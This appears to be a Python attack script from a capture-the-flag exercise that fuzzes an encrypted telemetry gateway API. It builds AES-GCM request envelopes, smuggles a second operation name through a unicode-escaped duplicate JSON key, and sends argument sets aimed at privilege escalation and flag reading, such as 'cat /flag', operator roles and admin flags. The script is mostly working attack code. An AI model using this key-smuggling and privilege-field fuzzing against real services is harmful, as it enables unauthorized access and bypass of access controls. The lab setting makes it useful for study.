#!/usr/bin/env python3
"""Sweep the filtered list of never-before-tested names (untested_plausible.json) with {} and rich args."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

def main():
    names = json.load(open('/home/thinh/ctf/bypassctf/scratch/73/untested_plausible.json'))
    g = gw.Gateway(); g.boot()
    RICH = {"path":"/flag","file":"/flag","filename":"/flag","cmd":"cat /flag","q":"flag","id":"R0000",
            "rule":"R0000","channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa",
            "typ":"operator","as":"operator","operator":True,"admin":True,"privileged":True,"elevated":True,
            "node":"tele-a1","host":"tele-a1","value":1,"for_s":60,"severity":"crit","enabled":True,
            "owner":"netops","revision":1,"action":"page","metric":"cpu.load","host_glob":"*",
            "guest_token":g.token,"token":g.token,"sid":g.sid,"session":g.sid,"user":"operator",
            "reason":"incident review","service":"blackbox-telemetry-gateway","version":"1.4.2"}
    hits=0; n=0
    for mode, args in [("{}", {}), ("rich", RICH)]:
        for name in names:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(args) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", repr(name), mode, repr(e)[:40], flush=True); time.sleep(1.0); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", mode, repr(name), "=>", st, body[:300], flush=True)
            time.sleep(0.4)
            if n % 40 == 0: print("progress", n, "hits", hits, flush=True)
        print("done mode", mode, "n", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
